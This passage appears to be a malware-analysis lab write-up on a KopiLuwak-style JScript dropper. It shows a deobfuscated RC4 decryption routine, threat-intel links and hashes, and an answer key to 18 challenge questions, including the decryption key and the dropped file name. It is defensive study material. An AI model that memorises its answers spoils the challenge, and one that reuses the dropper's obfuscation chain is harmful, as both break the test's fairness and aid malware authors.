    var rc4_key = [];
    var index = 0;
    var temp_byte;
    var decrypted_data = '';

    for (var i = 0; i < 256; i++) {
        rc4_key[i] = i;
    }
    for (var i = 0; i < 256; i++) {
        index = (index + rc4_key[i] + key.charCodeAt(i % key.length)) % 256;
        temp_byte = rc4_key[i];
        rc4_key[i] = rc4_key[index];
        rc4_key[index] = temp_byte;
    }

    var i = 0;
    var index = 0;
    for (var y = 0; y < data.length; y++) {
        i = (i + 1) % 256;
        index = (index + rc4_key[i]) % 256;
        temp_byte = rc4_key[i];
        rc4_key[i] = rc4_key[index];
        rc4_key[index] = temp_byte;
        decrypted_data += String.fromCharCode(data[y] ^ rc4_key[(rc4_key[i] + rc4_key[index]) % 256]);
    }

    return decrypted_data;
}
```

 - https://securelist.com/kopiluwak-a-new-javascript-payload-from-turla/77429/
     - "2f532d6baec3d0ec7b1f98aed4774843"
     - C:\\\\Users\\\<USERNAME\>\\AppData\\Local\\Microsoft\\Windows\\mailform.js
 - https://www.virustotal.com/gui/url/f98246fc403c2f45efead68d047f188cc00b21676a892e8cfbe1a511af8363c7
     - 1 / 92 (Sophos: Malware)
     - 2 years ago
 - https://www.virustotal.com/gui/domain/folk-cantabria.com/detection
     - 0 / 94
     - 8 years ago

1. What is the sha256 hash of the doc file ? ff2c8cadaa0fd8da6138cce6fce37e001f53a5d9ceccd67945b15ae273f4d751
2. Multiple streams contain macros in this document. Provide the number of lowest one. 8
3. What is the decryption key of the obfuscated code ? EzZETcSXyKAdF_e5I2i1
4. What is the name of the dropped file ? maintools.js
5. This script uses what language ? JScript
6. What is the name of the variable that is assigned the command-line arguments ? wvy1
7. How many command-line arguments does this script expect ? 1
8. What instruction is executed if this script encounters an error ? WScript.Quit()
9. What function returns the next stage of code (i.e. the first round of obfuscated code) ? y3zb
10. The function LXv5 is an important function, what variable is assigned a key string value in determining what this function does ? LUK7
11. What encoding scheme is this function responsible for decoding ? Base64
12. In the function CpPT, the first two for loops are responsible for what important part of this function ? Key-scheduling algorithm
13. The function CpPT requires two arguments, where does the value of the first argument come from ? command-line argument
14. For the function CpPT, what does the first argument represent ? key
15. What encryption algorithm does the function CpPT implement in this script ? RC4
16. What function is responsible for executing the deobfuscated code ? Eval
17. What Windows Script Host program can be used to execute this script in command-line mode ? cscript.exe
18. What is the name of the first function defined in the deobfuscated code ? UspD